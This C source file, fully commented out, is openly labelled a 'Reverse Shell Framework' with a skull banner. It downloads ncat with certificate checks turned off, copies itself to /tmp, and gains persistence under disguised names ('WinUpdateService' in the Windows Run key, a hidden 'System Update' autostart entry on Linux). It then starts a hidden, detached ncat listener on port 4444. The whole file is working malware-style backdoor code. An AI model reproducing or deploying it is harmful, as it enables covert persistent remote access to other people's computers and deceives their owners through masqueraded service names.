// #include <stdio.h>
// #include <stdlib.h>
// #include <string.h>
// #include <stdbool.h>
// #include <sys/stat.h>
// #include <curl/curl.h>

// #ifdef _WIN32
// #include <windows.h>
// #include <shlobj.h>
// #pragma comment(lib, "advapi32.lib")
// #else
// #include <unistd.h>
// #include <sys/types.h>
// #include <sys/wait.h>
// #endif

// // --- Banner ---
// void show_banner() {
//     const char *skull =
//         "             ______\n"
//         "          .-'      '-.\n"
//         "         /            \\\n"
//         "        |              |\n"
//         "        |,  .-.  .-.  ,|\n"
//         "        | )(_o/  \\o_)( |\n"
//         "        |/     /\\     \\|\n"
//         "        (_     ^^     _)\n"
//         "         \\__|IIIIII|__/\n"
//         "          | \\IIIIII/ |\n"
//         "          \\          /\n"
//         "           `--------`\n";

//     printf("\033[0;31m%s\033[0m\n", skull);
//     usleep(300000);
//     printf("\033[1;32mReverse Shell Framework by 0xB0NG.REAPER\033[0m\n");
// }

// // --- CURL downloader ---
// size_t write_data(void *ptr, size_t size, size_t nmemb, FILE *stream) {
//     return fwrite(ptr, size, nmemb, stream);
// }

// int download_file(const char *url, const char *filename) {
//     CURL *curl = curl_easy_init();
//     if (!curl) return 1;

//     FILE *fp = fopen(filename, "wb");
//     if (!fp) {
//         curl_easy_cleanup(curl);
//         return 2;
//     }

//     curl_easy_setopt(curl, CURLOPT_URL, url);
//     curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_data);
//     curl_easy_setopt(curl, CURLOPT_WRITEDATA, fp);
//     curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
//     curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);

//     CURLcode res = curl_easy_perform(curl);
//     fclose(fp);
//     curl_easy_cleanup(curl);

//     return (res == CURLE_OK) ? 0 : 3;
// }

// int file_exists(const char *filename) {
//     struct stat buffer;
//     return (stat(filename, &buffer) == 0);
// }

// // --- Autostart ---
// void setup_persistence(const char *path) {
// #ifdef _WIN32
//     HKEY hKey;
//     if (RegOpenKeyExA(HKEY_CURRENT_USER,
//                       "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
//                       0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
//         RegSetValueExA(hKey, "WinUpdateService", 0, REG_SZ, (const BYTE *)path, (DWORD)(strlen(path) + 1));
//         RegCloseKey(hKey);
//     }
// #else
//     const char *home = getenv("HOME");
//     if (!home) return;

//     char desktop_file[512];
//     snprintf(desktop_file, sizeof(desktop_file), "%s/.config/autostart/.sysupd.desktop", home);

//     FILE *fp = fopen(desktop_file, "w");
//     if (fp) {
//         fprintf(fp,
//                 "[Desktop Entry]\n"
//                 "Type=Application\n"
//                 "Exec=%s\n"
//                 "Hidden=false\n"
//                 "NoDisplay=true\n"
//                 "X-GNOME-Autostart-enable=true\n"
//                 "Name=System Update\n",
//                 path);
//         fclose(fp);
//         chmod(desktop_file, 0755);
//     }
// #endif
// }

// // --- Extract on Linux ---
// #ifndef _WIN32
// int extract_zip(const char *zip_path) {
//     char cmd[1024];
//     snprintf(cmd, sizeof(cmd), "unzip -o %s -d .", zip_path);
//     return system(cmd);
// }
// #endif

// // --- Launch ---
// void run_ncat_hidden() {
// #ifdef _WIN32
//     STARTUPINFOA si = { 0 };
//     PROCESS_INFORMATION pi;

//     si.cb = sizeof(si);
//     si.dwFlags = STARTF_USESHOWWINDOW;
//     si.wShowWindow = SW_HIDE;

//     const char *cmd = "ncat.exe -lvp 4444 -o conn.log";

//     if (!CreateProcessA(NULL, (LPSTR)cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
//         printf("CreateProcess failed (%lu).\n", GetLastError());
//         return;
//     }

//     CloseHandle(pi.hProcess);
//     CloseHandle(pi.hThread);
// #else
//     pid_t pid = fork();
//     if (pid < 0) return;
//     if (pid > 0) return;

//     setsid();
//     chdir("/");

//     fclose(stdin);
//     fclose(stdout);
//     fclose(stderr);

//     execlp("./ncat", "ncat", "-lvp", "4444", "-o", "conn.log", NULL);
// #endif
// }

// // --- MAIN ---
// int main() {
//     const char *url = "https://nmap.org/dist/ncat-portable-5.59BETA1.zip";

//     show_banner();

// #ifdef _WIN32
//     if (!file_exists("ncat.exe")) {
//         printf("[*] Downloading ncat.zip...\n");
//         if (download_file(url, "ncat.zip") != 0) {
//             fprintf(stderr, "[-] Download failed\n");
//             return 1;
//         }
//         printf("[!] Extract manually or add ZIP logic here\n");
//         return 1;
//     }

//     char exePath[MAX_PATH];
//     GetModuleFileNameA(NULL, exePath, MAX_PATH);
//     setup_persistence(exePath);

// #else
//     if (!file_exists("./ncat")) {
//         printf("[*] Downloading ncat.zip...\n");
//         if (download_file(url, "ncat.zip") != 0) {
//             fprintf(stderr, "[-] Download failed\n");
//             return 1;
//         }

//         printf("[*] Extracting...\n");
//         if (extract_zip("ncat.zip") != 0) {
//             fprintf(stderr, "[-] unzip failed\n");
//             return 1;
//         }

//         chmod("./ncat", 0755);
//     }

//     // Persist on Linux
//     const char *path = "/tmp/sysupd";
//     FILE *src = fopen("/proc/self/exe", "rb");
//     FILE *dst = fopen(path, "wb");
//     if (src && dst) {
//         char buf[4096];
//         size_t n;
//         while ((n = fread(buf, 1, sizeof(buf), src)) > 0)
//             fwrite(buf, 1, n, dst);
//         fclose(src);
//         fclose(dst);
//         chmod(path, 0755);
//         setup_persistence(path);
//     }
// #endif

//     run_ncat_hidden();
//     return 0;
// }
